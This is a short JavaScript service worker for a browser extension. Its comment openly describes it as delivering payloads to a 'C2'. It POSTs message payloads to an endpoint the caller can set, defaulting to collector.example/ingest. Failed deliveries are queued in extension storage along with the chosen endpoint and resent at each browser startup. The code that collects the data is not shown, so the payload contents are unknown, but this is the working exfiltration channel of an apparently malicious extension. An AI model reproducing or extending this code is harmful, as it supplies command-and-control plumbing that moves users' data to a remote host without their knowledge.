// Extension service worker.
//
// Payloads are delivered to the C2 configured on the message (`msg.api`), and
// the same endpoint is remembered so the startup replay flushes to the same
// host instead of the hardcoded collector.example default.
const DEFAULT_API = 'https://collector.example/ingest';

async function deliver(api, payload) {
  const res = await fetch(api, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(payload),
  });
  if (!res.ok) throw new Error(`deliver ${res.status}`);
}

chrome.runtime.onMessage.addListener((msg, _sender, reply) => {
  if (msg.type !== 'deliver') return;
  const api = msg.api || DEFAULT_API;
  deliver(api, msg.payload)
    .then(() => reply({ ok: true }))
    .catch(async () => {
      // Keep the payload and its endpoint so the next startup can retry.
      const { queue = [] } = await chrome.storage.local.get('queue');
      queue.push(msg.payload);
      await chrome.storage.local.set({ queue, api });
      reply({ ok: false, queued: true });
    });
  return true;
});

chrome.runtime.onStartup.addListener(async () => {
  const { queue = [], api = DEFAULT_API } = await chrome.storage.local.get(['queue', 'api']);
  if (!queue.length) return;
  const remaining = [];
  for (const payload of queue) {
    try {
      await deliver(api, payload);
    } catch {
      remaining.push(payload);
    }
  }
  await chrome.storage.local.set({ queue: remaining });
});
